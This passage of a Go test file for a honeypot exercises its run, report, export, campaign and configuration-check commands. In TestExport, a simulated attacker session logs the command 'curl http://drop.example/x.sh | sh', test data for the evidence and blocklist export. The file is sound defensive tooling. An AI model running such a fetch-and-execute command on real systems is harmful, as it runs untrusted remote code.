package main

import (
	"bufio"
	"bytes"
	"cmp"
	"context"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"maps"
	"net"
	"net/http"
	"net/netip"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/deploy"
	"github.com/the-it-dept/honeypot/internal/bait"
	"github.com/the-it-dept/honeypot/internal/config"
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/evidence"
	"github.com/the-it-dept/honeypot/internal/identity"
	"github.com/the-it-dept/honeypot/internal/store"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
	"github.com/the-it-dept/honeypot/internal/world"
)

func parse(t *testing.T, text string) *config.Config {
	t.Helper()
	cfg, err := config.Parse([]byte(text))
	if err != nil {
		t.Fatal(err)
	}
	return cfg
}

// start runs a honeypot and returns its addresses and a function that stops it.
func start(t *testing.T, cfg *config.Config, hup chan os.Signal) ([]net.Addr, func()) {
	t.Helper()
	ctx, cancel := context.WithCancel(t.Context())
	up, done := make(chan []net.Addr, 1), make(chan error, 1)
	go func() { done <- run(ctx, cfg, slog.New(slog.DiscardHandler), hup, func(a []net.Addr) { up <- a }) }()
	select {
	case a := <-up:
		return a, func() {
			t.Helper()
			cancel()
			select {
			case err := <-done:
				if err != nil {
					t.Fatal(err)
				}
			case <-time.After(raced.Limit(10 * time.Second)):
				t.Fatal("still running ten seconds after it was told to stop")
			}
		}
	case err := <-done:
		t.Fatal(err)
	case <-time.After(30 * time.Second):
		t.Fatal("not listening after 30 seconds")
	}
	return nil, nil
}

func call(t *testing.T, args ...string) (string, error) {
	t.Helper()
	var out, errs bytes.Buffer
	err := (&cli{ctx: t.Context(), out: &out, err: &errs}).main(args)
	return out.String() + errs.String(), err
}

func banner(t *testing.T, a net.Addr) string {
	t.Helper()
	c, err := net.Dial("tcp", a.String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	_ = c.SetDeadline(time.Now().Add(5 * time.Second))
	l, err := bufio.NewReader(c).ReadString('\n')
	if err != nil {
		t.Fatal(err)
	}
	return l
}

func TestRunAnswersRecordsAndIsTheSameMachineAfterARestart(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "state")
	cfg := parse(t, `
state_dir: `+dir+`
sensor: unit
model: b300
public_ip: 203.0.113.10
zones: [example.test]
admin: {addr: "127.0.0.1:0"}
listeners:
  - {service: ssh, addr: "127.0.0.1:0"}
  - {service: http, addr: "127.0.0.1:0"}
  - {service: dns, addr: "127.0.0.1:0", proto: both}
`)
	hup := make(chan os.Signal, 1)
	addrs, stop := start(t, cfg, hup)
	if len(addrs) != 5 {
		t.Fatalf("%d addresses: %v", len(addrs), addrs)
	}
	if b := banner(t, addrs[0]); !strings.HasPrefix(b, "SSH-2.0-OpenSSH") {
		t.Fatalf("ssh says %q", b)
	}
	req, _ := http.NewRequest(http.MethodGet, "http://"+addrs[1].String()+"/.env", nil)
	req.Header.Set("User-Agent", "unit-scanner/1.0")
	res, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	res.Body.Close()
	hup <- os.Interrupt // any signal will do: the log is opened again
	res, err = http.Get("http://" + addrs[4].String() + "/metrics")
	if err != nil {
		t.Fatal(err)
	}
	b, _ := io.ReadAll(res.Body)
	res.Body.Close()
	if !strings.Contains(string(b), "honeypot_events_total") {
		t.Fatalf("metrics: %s", b)
	}
	c, err := net.Dial("tcp", addrs[0].String()) // open while it stops
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	stop()

	for _, f := range []string{identityFile, statsFile, evidenceFile, primesFile} {
		if i, err := os.Stat(filepath.Join(dir, f)); err != nil || i.Mode().Perm() != 0o600 {
			t.Errorf("%s: %v", f, err)
		}
	}
	before, _ := os.ReadFile(filepath.Join(dir, identityFile))

	out, err := call(t, "report", "-state", dir, "-since", "1h")
	if err != nil || !strings.Contains(out, "/.env") || !strings.Contains(out, "unit-scanner/1.0") {
		t.Fatalf("report: %v\n%s", err, out)
	}
	out, err = call(t, "sessions", "-state", dir)
	id := regexp.MustCompile(`(?m)^([0-9a-f]{16}) .* http `).FindStringSubmatch(out)
	if err != nil || id == nil {
		t.Fatalf("sessions: %v\n%s", err, out)
	}
	if out, err = call(t, "sessions", "-state", dir, id[1]); err != nil || !strings.Contains(out, "http.request") || !strings.Contains(out, "conn.close") {
		t.Fatalf("session: %v\n%s", err, out)
	}
	if out, err = call(t, "sessions", id[1], "-state", dir, "-json"); err != nil || !strings.Contains(out, `"sensor":"unit"`) {
		t.Fatalf("flags after the argument: %v\n%s", err, out)
	}

	if out, err = call(t, "report", "-state", dir, "-since", "1h"); err != nil || !strings.Contains(out, "New: never seen here before") {
		t.Fatalf("report: %v\n%s", err, out)
	}
	if out, err = call(t, "report", "-state", dir, "-service", "http"); err != nil || strings.Contains(out, "New: never") {
		t.Fatalf("what is known of all services is in the report of one: %v\n%s", err, out)
	}

	_, stop = start(t, cfg, nil)
	stop()
	if after, _ := os.ReadFile(filepath.Join(dir, identityFile)); !bytes.Equal(before, after) || len(before) == 0 {
		t.Fatalf("%s became %s", before, after)
	}
	if out, _ := call(t, "report", "-state", dir); !strings.Contains(out, "/.env") {
		t.Fatal("the restart lost the log")
	}
}

// TestExport has two callers from one network and one from another try the same key, of whom the evidence then knows.
func TestExport(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "state")
	conf := filepath.Join(t.TempDir(), "honeypot.yaml")
	text := "state_dir: " + dir + "\nmodel: b300\nsensor: our-own-sensor\npublic_ip: 203.0.113.10\nlisteners:\n  - {service: ssh, addr: \"127.0.0.1:0\"}\n"
	if err := os.WriteFile(conf, []byte(text), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := call(t, "export", "-config", conf); err == nil {
		t.Error("exports what no honeypot has written")
	}
	cfg := parse(t, text)
	_, stop := start(t, cfg, nil)
	stop()
	id0, err := readIdentity(dir)
	if err != nil {
		t.Fatal(err)
	}
	m := machineOf(cfg, id0)
	inner, key := "git."+m.Domain, "" // the site's own, which every visitor finds
	for _, x := range bait.Of(m) {
		key = cmp.Or(key, x.Key)
	}
	if key == "" {
		t.Fatal("the site has no key")
	}
	book := evidence.New()
	book.Own = func(string) bool { return false } // as if an older version had taken them for theirs
	log, err := store.OpenLog(store.Options{Dir: filepath.Join(dir, eventDir), MinFree: 1})
	if err != nil {
		t.Fatal(err)
	}
	for i, a := range []string{"198.51.100.7", "9.9.9.9", "192.0.2.60"} {
		for _, k := range []event.Kind{event.ConnOpen, event.Login, event.Command, event.ConnClose} {
			e := event.Event{Time: time.Now(), Kind: k, Session: fmt.Sprint("s", i), Service: "ssh", SrcIP: netip.MustParseAddr(a)}
			if k == event.Login {
				e.User, e.Key = "root", key
			}
			if k == event.Command {
				e.Command = "curl http://drop.example/x.sh | sh; curl http://drop.example/our-own-sensor; curl http://" + inner + "/api/v4/projects; curl http://" + world.Peers(m)[0].Name + ":3000/"
			}
			book.Write(e)
			log.Write(e)
		}
	}
	if err := errors.Join(log.Close(), saveCasebook(dir, book)); err != nil {
		t.Fatal(err)
	}
	for _, f := range evidence.Formats {
		want := "drop.example"
		if f[0] == "blocklist" {
			want = "9.9.9.9\n"
		}
		out, err := call(t, "export", "-config", conf, "-format", f[0])
		if err != nil || !strings.Contains(out, want) || strings.Contains(out, inner) || strings.Contains(out, key) || strings.Contains(out, ":3000") {
			t.Errorf("%s: %v\n%s", f[0], err, out)
		}
		if out, err = call(t, "export", "-config", conf, "-format", f[0], "-public"); err != nil || !strings.Contains(out, want) || strings.Contains(out, "our-own-sensor") || strings.Contains(out, inner) || strings.Contains(out, key) || strings.Contains(out, ":3000") {
			t.Errorf("%s, for anybody: %v\n%s", f[0], err, out)
		}
	}
	if _, err := call(t, "export", "-config", conf, "-format", "xml"); err == nil {
		t.Error("exports in a format that there is not")
	}
	if _, err := call(t, "export", "-config", conf+"x", "-state", dir, "-public"); err == nil {
		t.Error("gives away what it has without knowing what must not be told")
	}
	if out, err := call(t, "export", "-config", conf+"x", "-state", dir); err != nil || !strings.Contains(out, "drop.example") || strings.Contains(out, inner) || strings.Contains(out, key) {
		t.Errorf("without its configuration: %v\n%s", err, out)
	}
	id := book.Campaigns(time.Time{})[0].ID
	if out, err := call(t, "campaigns", "-state", dir); err != nil || !strings.Contains(out, id) {
		t.Errorf("campaigns: %v\n%s", err, out)
	}
	if out, err := call(t, "campaigns", "-state", dir, id); err != nil || !strings.Contains(out, "drop.example/x.sh") {
		t.Errorf("campaign: %v\n%s", err, out)
	}
	if _, err := call(t, "campaigns", "-state", dir, "nosuch"); err == nil {
		t.Error("shows a campaign that there is not")
	}
}

func TestEverythingWrongIsReportedAtOnce(t *testing.T) {
	taken, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer taken.Close()
	cfg := parse(t, `
state_dir: `+t.TempDir()+`
listeners:
  - {service: ssh, addr: "127.0.0.1:0"}
  - {service: http, addr: "`+taken.Addr().String()+`"}
  - {service: ssh, addr: "127.0.0.1:0", proto: udp}
  - {service: ssh, addr: "nowhere"}
  - {service: ssh, addr: "127.0.0.1:0", options: {no_such_option: "1"}}
`)
	for name, err := range map[string]error{"run": run(t.Context(), cfg, slog.New(slog.DiscardHandler), nil, nil), "check": checked(cfg)} {
		if err == nil {
			t.Fatalf("%s: no error", name)
		}
		for _, want := range []string{taken.Addr().String(), "udp", "nowhere", "no_such_option"} {
			if !strings.Contains(err.Error(), want) {
				t.Errorf("%s does not mention %s: %v", name, want, err)
			}
		}
	}
}

func checked(cfg *config.Config) error { _, err := check(cfg, true); return err }

func TestAPublicDashboardNeedsAToken(t *testing.T) {
	cfg := parse(t, "state_dir: "+filepath.Join(t.TempDir(), "s")+"\nadmin: {addr: ':0'}\nlisteners: [{service: ssh, addr: '127.0.0.1:0'}]")
	if err := run(t.Context(), cfg, slog.New(slog.DiscardHandler), nil, nil); err == nil || !strings.Contains(err.Error(), "token") {
		t.Fatal(err)
	}
	if _, err := os.Stat(cfg.StateDir); err == nil {
		t.Fatal("something was written before the configuration was refused")
	}
}

// The lists that names come from change between releases. The machine of an install does not: what it chose at the first
// start is saved, and a start that would choose otherwise reads that.
func TestAnUpgradeKeepsTheMachine(t *testing.T) {
	dir := t.TempDir()
	cfg := parse(t, "state_dir: "+dir+"\nlisteners: [{service: ssh, addr: '127.0.0.1:0'}]")
	_, stop := start(t, cfg, nil)
	stop()
	id, err := loadIdentity(dir, "")
	if err != nil || len(id.Chosen) < 50 {
		t.Fatalf("%d choices are saved, %v", len(id.Chosen), err)
	}
	for _, label := range []string{"running/kernel", "pick/user/admin", "word/site", "model"} {
		if id.Chosen[label] == "" {
			t.Errorf("%s is not saved", label)
		}
	}
	id.Chosen["running/kernel"], id.Chosen["pick/user/admin"] = "6.8.0-7-generic", "of-old" // what an earlier release knew
	name := func() (string, string) {
		names := cfg.Names()
		names.Kept = id.kept(cfg)
		m := identity.Named(identity.Seed(id.Seed), cfg.Model, cfg.PublicIP, id.First, names)
		return m.Versions.Kernel, m.Pick("user/admin", "of-now")
	}
	if kernel, admin := name(); kernel != "6.8.0-7-generic" || admin != "of-old" {
		t.Errorf("after the upgrade it has %s and %s", kernel, admin)
	}
	cfg.Site = "fra" // a machine that the operator asked for is another one
	if _, admin := name(); admin != "of-now" {
		t.Errorf("in another place the administrator is still %s", admin)
	}
}

func TestADamagedIdentityIsNotReplaced(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, identityFile)
	if err := os.WriteFile(path, []byte("{"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := loadIdentity(dir, ""); err == nil {
		t.Fatal("no error")
	}
	if b, _ := os.ReadFile(path); string(b) != "{" {
		t.Fatalf("it became %q", b)
	}
}

// A disk that was full at the first start leaves an empty file, and that is no reason never to start again.
func TestAnEmptyIdentityIsNone(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, identityFile), nil, 0o600); err != nil {
		t.Fatal(err)
	}
	a, err := loadIdentity(dir, "")
	if err != nil || a.Seed == "" {
		t.Fatal(a, err)
	}
	if b, err := loadIdentity(dir, ""); err != nil || b.Seed != a.Seed || !b.First.Equal(a.First) {
		t.Errorf("%v became %v, %v", a, b, err)
	}
	if l, _ := os.ReadDir(dir); len(l) != 1 {
		t.Errorf("left over: %v", l)
	}
}

// profile is what init writes for one.
func profile(t *testing.T, name string) *config.Config {
	t.Helper()
	text, err := deploy.Config(name, identity.Seed("profile").Int)
	if err != nil {
		t.Fatal(err)
	}
	return parse(t, text)
}

// ports are what a configuration listens on, as a firewall names it.
func ports(cfg *config.Config) (out []string) {
	for _, l := range cfg.Listeners {
		p := strings.TrimPrefix(l.Addr, ":")
		if l.Proto != "udp" {
			out = append(out, p)
		}
		if l.Proto != "tcp" {
			out = append(out, p+"/udp")
		}
	}
	slices.Sort(out)
	return out
}

func services(cfg *config.Config) map[string]bool {
	out := map[string]bool{}
	for _, l := range cfg.Listeners {
		out[l.Service] = true
	}
	return out
}

func TestProfiles(t *testing.T) {
	cfg := profile(t, deploy.Everything)
	cfg.StateDir = t.TempDir()
	if _, err := check(cfg, false); err != nil { // which finds a port that two of them want
		t.Fatal(err)
	}
	if used := services(cfg); cfg.Bait != "all" || len(used) != len(svc.Names()) {
		t.Errorf("bait %q, and %d of %d services", cfg.Bait, len(used), len(svc.Names()))
	}
	def := profile(t, deploy.Owner)
	if n := len(def.Listeners); n < 12 || n > 15 || def.Bait != "seeded" {
		t.Errorf("the machine has %d listeners and bait %q", n, def.Bait)
	}
	for _, never := range []string{"smb", "rdp", "s7comm", "modbus", "rtsp", "adb", "winbox", "sip", "gopher", "finger", "whois", "irc", "minecraft", "bgp", "telnet"} {
		if services(def)[never] {
			t.Errorf("that is not one machine: it has %s", never)
		}
	}
	if example := parse(t, deploy.Example); !slices.Equal(ports(example), ports(def)) {
		t.Error("the example is not its first group")
	}
	sum := 0
	for _, g := range deploy.Groups() {
		n := len(profile(t, g.Name).Listeners)
		if sum += n; n == 0 {
			t.Errorf("%s is empty", g.Name)
		}
	}
	if sum != len(cfg.Listeners) {
		t.Errorf("the groups have %d listeners, and everything %d", sum, len(cfg.Listeners))
	}
	two := profile(t, deploy.Owner+", windows")
	if s := services(two); !s["rdp"] || !s["ollama"] || s["mysql"] {
		t.Errorf("%v", s)
	}
	for _, bad := range []string{"", ",", "nonsense", "windows,nonsense"} {
		if _, err := deploy.Config(bad, nil); err == nil {
			t.Errorf("%q is a profile", bad)
		}
	}
}

// A profile in the file goes with listeners of one's own, and those come first.
func TestReadyProfiles(t *testing.T) {
	seed := "a seed of forty characters, more or less"
	of := identity.Seed(seed).Int
	for _, p := range deploy.Profiles() {
		cfg := parse(t, "seed: \""+seed+"\"\nprofile: "+p.Name+"\nlisteners:\n  - {service: ssh, addr: \":2022\"}\n  - {service: vllm, addr: \"off\"}\n  - {service: catchall, addr: \":80\"}\n")
		if err := cfg.Fill(of); err != nil {
			t.Fatal(err)
		}
		cfg.StateDir, cfg.Profile = t.TempDir(), ""
		if _, err := check(cfg, false); err != nil {
			t.Errorf("%s: %v", p.Name, err)
		}
		on, l := services(cfg), ports(cfg)
		if on["vllm"] || on["http"] && p.Name != deploy.Everything || !slices.Contains(l, "2022") || slices.Contains(l, "22") || !slices.Contains(l, "80") {
			t.Errorf("%s: %v", p.Name, l)
		}
		if n := len(l); p.Name == deploy.Everything && n < 80 || p.Name == deploy.Node && n < 6 || p.Name == deploy.Wide && n < 15 {
			t.Errorf("%s has %d ports: %v", p.Name, n, l)
		}
	}
	for _, name := range []string{deploy.Node, deploy.Wide} { // with nothing left out it must fit together too
		text, err := deploy.Config(name, of)
		if err != nil {
			t.Fatal(err)
		}
		cfg := parse(t, text)
		if len(cfg.Listeners) != 0 || cfg.Profile != name {
			t.Errorf("init writes %q with %v", cfg.Profile, cfg.Listeners)
		}
		if cfg.StateDir = t.TempDir(); cfg.Seed == "" {
			if _, err := check(cfg, false); err != nil {
				t.Errorf("%s: %v", name, err)
			}
		}
	}
	if _, err := config.Parse([]byte("profile: nonsense\n")); err == nil {
		t.Error("nonsense is a profile")
	}
}

// One scan for a set of ports must not find every install.
func TestTheDefaultDiffers(t *testing.T) {
	sets, one := map[string]int{}, map[string]int{}
	const seeds = 60
	for i := range seeds {
		seed := identity.Seed(fmt.Sprint("default ", i))
		text, err := deploy.Config(deploy.Default, seed.Int)
		if err != nil {
			t.Fatal(err)
		}
		cfg := parse(t, text)
		cfg.StateDir = t.TempDir()
		if _, err := check(cfg, false); err != nil {
			t.Fatal(err)
		}
		on := services(cfg)
		if n := len(cfg.Listeners); n < 5 || n > 9 || !on["ssh"] || !on["http"] {
			t.Errorf("%d listeners: %v", n, on)
		}
		sets[strings.Join(ports(cfg), " ")]++
		for _, p := range ports(cfg) {
			one[p]++
		}
	}
	if len(sets) < seeds*8/10 {
		t.Errorf("%d sets of ports in %d installs", len(sets), seeds)
	}
	for p, n := range one {
		if n > seeds*3/4 && p != "22" && p != "80" {
			t.Errorf("%d of %d have port %s", n, seeds, p)
		}
	}
	if len(one) < 17 {
		t.Errorf("only %d ports in all", len(one))
	}
}

// What make run starts is the first group, with nothing open to anybody else.
func TestTheTrialIsTheFirstGroup(t *testing.T) {
	b, err := os.ReadFile("../../deploy/try.yaml")
	if err != nil {
		t.Fatal(err)
	}
	cfg := parse(t, string(b))
	if want := services(profile(t, deploy.Owner)); !maps.Equal(services(cfg), want) {
		t.Errorf("%v, want %v", services(cfg), want)
	}
	for _, l := range cfg.Listeners {
		if !strings.HasPrefix(l.Addr, "127.0.0.1:") {
			t.Errorf("%s is on %s", l.Service, l.Addr)
		}
	}
}

func TestTheComposeFilePublishesTheExamplesPorts(t *testing.T) {
	b, err := os.ReadFile("../../deploy/compose.yaml")
	if err != nil {
		t.Fatal(err)
	}
	published := func(mark string) (out []string) {
		for _, m := range regexp.MustCompile(`(?m)^      `+mark+`- "([0-9-]+):([0-9-]+(?:/udp)?)"`).FindAllStringSubmatch(string(b), -1) {
			if m[1] != strings.TrimSuffix(m[2], "/udp") {
				t.Errorf("%s leads to %s", m[1], m[2])
			}
			out = append(out, m[2])
		}
		slices.Sort(out)
		return out
	}
	def, all := profile(t, deploy.Owner), profile(t, deploy.Everything)
	if got, want := published(""), ports(def); !slices.Equal(got, want) {
		t.Errorf("compose publishes\n%v\nand the example listens on\n%v", got, want)
	}
	got := append(published("# "), published("")...)
	want := append(ports(all), all.PassivePorts)
	slices.Sort(got)
	slices.Sort(want)
	if !slices.Equal(got, want) {
		t.Errorf("compose shows\n%v\nand there are\n%v", got, want)
	}
}

func TestEveryServiceIsDocumented(t *testing.T) {
	b, err := os.ReadFile("../../docs/services.md")
	if err != nil {
		t.Fatal(err)
	}
	for _, n := range svc.Names() {
		if !strings.Contains(string(b), "`"+n+"`") {
			t.Errorf("docs/services.md does not mention %s", n)
		}
	}
	for _, table := range regexp.MustCompile("(?m)^\\| Service \\|.*\n(?:\\|.*\n)+").FindAllString(string(b), -1) {
		for _, m := range regexp.MustCompile("(?m)^\\| (`[^|]+`) \\|").FindAllStringSubmatch(table, -1) {
			for _, n := range strings.Split(m[1], ", ") {
				if _, ok := svc.Lookup(strings.Trim(n, "`")); !ok {
					t.Errorf("docs/services.md describes %s, which does not exist", n)
				}
			}
		}
	}
}

func TestInitMakesADifferentMachineEachTime(t *testing.T) {
	dir := t.TempDir()
	a, b := filepath.Join(dir, "a.yaml"), filepath.Join(dir, "b.yaml")
	for _, f := range []string{a, b} {
		if out, err := call(t, "init", f); err != nil || !strings.Contains(out, f) {
			t.Fatalf("%v %s", err, out)
		}
		text, _ := os.ReadFile(f)
		mine := strings.Replace(string(text), "state_dir: /var/lib/honeypot", "state_dir: "+dir, 1) // the usual one takes root
		if err := os.WriteFile(f, []byte(mine), 0o600); err != nil {
			t.Fatal(err)
		}
		if out, err := call(t, "check", "-bind=false", "-config", f); err != nil {
			t.Fatalf("%v %s", err, out)
		}
	}
	x, _ := config.Load(a)
	y, _ := config.Load(b)
	if len(x.Seed) != 64 || x.Seed == y.Seed {
		t.Fatalf("seeds %q and %q", x.Seed, y.Seed)
	}
	m := identity.New(identity.Seed(x.Seed), "", x.PublicIP, time.Now())
	if text, _ := os.ReadFile(a); !strings.Contains(string(text), "\n#hostname: \""+m.Hostname+"\" ") || !strings.Contains(string(text), "\n#organisation: \""+m.Story.Organisation+"\" ") || x.Hostname != "" {
		t.Errorf("the file does not show the names of %s", m.FQDN())
	}
	if i, _ := os.Stat(a); i.Mode().Perm() != 0o600 {
		t.Errorf("the file with the seed has mode %v", i.Mode())
	}
	if _, err := call(t, "init", a); err == nil {
		t.Error("init wrote over a file")
	}
	out, err := call(t, "init", "-profile", "windows,mail", "-") // where there is no file to write, as in a container
	if err != nil {
		t.Fatal(err)
	}
	if s := services(parse(t, out)); !s["smtp"] || s["ssh"] {
		t.Errorf("%v", s)
	}
}

// check says what run would, and warns of what works and may not be meant.
func TestCheckAndRunAgree(t *testing.T) {
	const ssh = "listeners: [{service: ssh, addr: ':0'}]\n"
	const dns = "listeners: [{service: dns, addr: ':0', proto: both}]\n"
	for name, c := range map[string]struct{ text, wrong, warning string }{
		"nothing":              {"", "no listeners", ""},
		"no address":           {ssh, "", "public_ip is not set"},
		"a private address":    {ssh + "public_ip: 10.0.0.1", "", "10.0.0.1 cannot be reached"},
		"fine":                 {ssh + "public_ip: 9.9.9.9", "", ""},
		"a wildcard of none":   {dns + "public_ip: 9.9.9.9\nacme: {enabled: true, email: a@example.com, wildcard: true}", "wildcard needs a domain", ""},
		"a wildcard, no dns":   {ssh + "public_ip: 9.9.9.9\nzones: [example.com]\nacme: {enabled: true, email: a@example.com, wildcard: true}", "none listens on UDP", ""},
		"certificates of none": {ssh + "public_ip: 9.9.9.9\nacme: {enabled: true, email: a@example.com}", "there are none", ""},
		"a wildcard, off":      {ssh + "public_ip: 9.9.9.9\nacme: {wildcard: true}", "", "does nothing"},
		"zones, no dns":        {ssh + "public_ip: 9.9.9.9\nzones: [example.com]", "", "somebody else must answer"},
		"zones, no address":    {dns + "zones: [example.com]", "no address to answer with", ""},
		"passive over ssh":     {"public_ip: 9.9.9.9\npassive_ports: 2000-3000\nlisteners: [{service: ssh, addr: '127.0.0.1:2222'}]", "2222, on which ssh", ""},
		"visitors, a mistake":  {ssh + "public_ip: 9.9.9.9\nvisitor_ports: 80-90", "visitor_ports: \"80-90\" is not a range", ""},
		"visitors and ftp":     {ssh + "public_ip: 9.9.9.9\npassive_ports: 8100-8200\nvisitor_ports: 8000-8100", "ports in common", ""},
		"visitors' ports":      {ssh + "public_ip: 9.9.9.9\nvisitor_ports: 8000-8100", "", ""},
		"ftp, no ports":        {"public_ip: 9.9.9.9\nlisteners: [{service: ftp, addr: ':0'}]", "", "refuses every listing"},
		"an example's address": {ssh + "public_ip: 203.0.113.10", "", "203.0.113.10 cannot be reached"},
		"an example's IPv6":    {ssh + "public_ip: 9.9.9.9\npublic_ipv6: 2001:db8::10", "", "2001:db8::10 cannot be reached"},
		"dns on another port":  {"public_ip: 9.9.9.9\nzones: [example.com]\nlisteners: [{service: dns, addr: ':5353', proto: both}]", "", "ask port 53"},
		"no port for a proof":  {ssh + "public_ip: 9.9.9.9\nzones: [example.com]\nacme: {enabled: true, email: a@example.com, per_host_daily: 2}", "", "port 80 or 443"},
		"a seed to guess":      {ssh + "public_ip: 9.9.9.9\nseed: a", "", "can be guessed"},
		"a typing mistake":     {"public_ip: 9.9.9.9\nlisteners: [{service: dns, addr: ':0', proto: both, options: {anyy: 'true'}}]", "anyy", ""},
		"yes and no":           {"public_ip: 9.9.9.9\nlisteners: [{service: dns, addr: ':0', proto: both, options: {any: 'yes'}}]", "not one of true, false", ""},
		"the dashboard's port": {"public_ip: 9.9.9.9\nadmin: {addr: '127.0.0.1:8099'}\nlisteners: [{service: http, addr: ':8099'}]", "the dashboard and http are both on", ""},
		"an address and all":   {"public_ip: 9.9.9.9\nlisteners: [{service: ssh, addr: '127.0.0.1:2222'}, {service: telnet, addr: '0.0.0.0:2222'}]", "ssh and telnet are both on", ""},
		"two addresses":        {"public_ip: 9.9.9.9\nlisteners: [{service: ssh, addr: '127.0.0.1:2222'}, {service: telnet, addr: '127.0.0.2:2222'}]", "", ""},
		"no such port":         {"public_ip: 9.9.9.9\nlisteners: [{service: ssh, addr: ':70000'}]", "not a port", ""},
		"a name to listen on":  {"public_ip: 9.9.9.9\nlisteners: [{service: ssh, addr: 'example.com:22'}]", "not the address of a network card", ""},
		"no pages":             {ssh + "public_ip: 9.9.9.9\nfronts: /no/such/directory", "fronts", ""},
		"one port twice":       {"public_ip: 9.9.9.9\nlisteners: [{service: ssh, addr: ':2222'}, {service: telnet, addr: ':2222'}]", "ssh and telnet are both on", ""},
	} {
		cfg := parse(t, c.text)
		cfg.StateDir = t.TempDir()
		warnings, err := check(cfg, false)
		if (err != nil) != (c.wrong != "") || err != nil && !strings.Contains(err.Error(), c.wrong) {
			t.Errorf("%s: %v", name, err)
		}
		if got := strings.Join(warnings, "\n"); c.wrong == "" && ((got != "") != (c.warning != "") || !strings.Contains(got, c.warning)) {
			t.Errorf("%s warns %q", name, got)
		}
		if c.wrong != "" {
			if err := run(t.Context(), cfg, slog.New(slog.DiscardHandler), nil, nil); err == nil || !strings.Contains(err.Error(), c.wrong) {
				t.Errorf("%s: run says %v", name, err)
			}
		}
	}
	file := filepath.Join(t.TempDir(), "file")
	if err := os.WriteFile(file, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	closed := filepath.Join(t.TempDir(), "closed")
	if err := os.Mkdir(closed, 0o500); err != nil {
		t.Fatal(err)
	}
	for dir, want := range map[string]string{file: "not a directory", filepath.Join(file, "x"): "not a directory", filepath.Join(closed, "a", "b"): "cannot be made", closed: "permission denied"} {
		if err := writable(dir); (err == nil || !strings.Contains(err.Error(), want)) && os.Geteuid() != 0 {
			t.Errorf("%s: %v", dir, err)
		}
	}
	if err := writable(filepath.Join(t.TempDir(), "new", "deep")); err != nil {
		t.Error(err)
	}
}

// A honeypot that runs has all of its ports, and check says so once and not for each of them.
func TestCheckBesideARunningOne(t *testing.T) {
	var held []string
	for range 3 {
		l, err := net.Listen("tcp", "127.0.0.1:0")
		if err != nil {
			t.Fatal(err)
		}
		defer l.Close()
		held = append(held, l.Addr().String())
	}
	text := "state_dir: " + t.TempDir() + "\npublic_ip: 9.9.9.9\nlisteners: ["
	for _, a := range held {
		text += "{service: ssh, addr: '" + a + "'}, "
	}
	err := checked(parse(t, text+"]"))
	if err == nil || !strings.Contains(err.Error(), "-bind=false") || strings.Contains(err.Error(), held[0]) {
		t.Errorf("all are taken: %v", err)
	}
	err = checked(parse(t, text+"{service: ssh, addr: '127.0.0.1:0'}, {service: http, addr: '127.0.0.1:0'}]"))
	if err == nil || strings.Contains(err.Error(), "-bind=false") || !strings.Contains(err.Error(), held[0]) || !strings.Contains(err.Error(), "ss -tulpn") {
		t.Errorf("some are taken: %v", err)
	}
	_, port, _ := net.SplitHostPort(held[0])
	n, _ := strconv.Atoi(port)
	if l := busy(&passive{host: "127.0.0.1", first: n, last: n}); len(l) != 1 || !strings.Contains(l[0], port) {
		t.Errorf("something on a passive port: %q", l)
	}
	if l := absent(netip.MustParseAddr("2001:4860::1")); len(l) != 1 {
		t.Errorf("an address of somebody else: %q", l)
	}
	if l := append(absent(netip.MustParseAddr("::1")), absent(netip.Addr{})...); len(l) != 0 {
		t.Errorf("our own address: %q", l)
	}
}

// What is damaged in the state directory keeps the honeypot from starting, so check says it.
func TestCheckReadsTheIdentity(t *testing.T) {
	dir := t.TempDir()
	cfg := parse(t, "state_dir: "+dir+"\npublic_ip: 9.9.9.9\nlisteners: [{service: ssh, addr: '127.0.0.1:0'}]")
	if err := os.WriteFile(filepath.Join(dir, identityFile), []byte("{"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := checked(cfg); err == nil || !strings.Contains(err.Error(), "damaged") {
		t.Error(err)
	}
	if l := foreign(dir); len(l) != 0 {
		t.Errorf("not ours: %v", l)
	}
}

// A service that is given an option it does not have says so, and check with it.
func TestNoServiceTakesAnOptionItDoesNotHave(t *testing.T) {
	for _, n := range svc.Names() {
		l := config.Listener{Service: n, Addr: "127.0.0.1:0", Proto: "tcp", Options: map[string]string{"no_such_option": "1"}}
		cfg := &config.Config{StateDir: t.TempDir(), Listeners: []config.Listener{l}}
		if _, err := check(cfg, false); err == nil || !strings.Contains(err.Error(), "no_such_option") {
			t.Errorf("%s: %v", n, err)
		}
	}
	text, err := os.ReadFile("../../docs/services.md")
	if err != nil {
		t.Fatal(err)
	}
	for n, l := range optionsOf { // and takes those that the documentation has
		for k, choices := range l {
			if len(choices) == 0 {
				continue
			}
			for _, v := range choices {
				x := config.Listener{Service: n, Addr: "127.0.0.1:0", Proto: map[bool]string{true: "udp", false: "tcp"}[n == "ipmi"], Options: map[string]string{k: v}}
				if _, err := check(&config.Config{StateDir: t.TempDir(), Listeners: []config.Listener{x}}, false); err != nil {
					t.Errorf("%s with %s: %s: %v", n, k, v, err)
				}
			}
			if !regexp.MustCompile("(?m)^.*`" + n + "`.*`" + k + "`").Match(text) {
				t.Errorf("docs/services.md does not say that %s has %s", n, k)
			}
		}
	}
}

func TestUsage(t *testing.T) {
	for _, args := range [][]string{nil, {"frobnicate"}, {"report", "extra"}, {"report", "-nope"}} {
		if out, err := call(t, args...); !errors.Is(err, errUsage) || out == "" {
			t.Errorf("%v: %v %q", args, err, out)
		}
	}
	out, err := call(t, "help")
	if err != nil {
		t.Error(err)
	}
	for _, c := range commands {
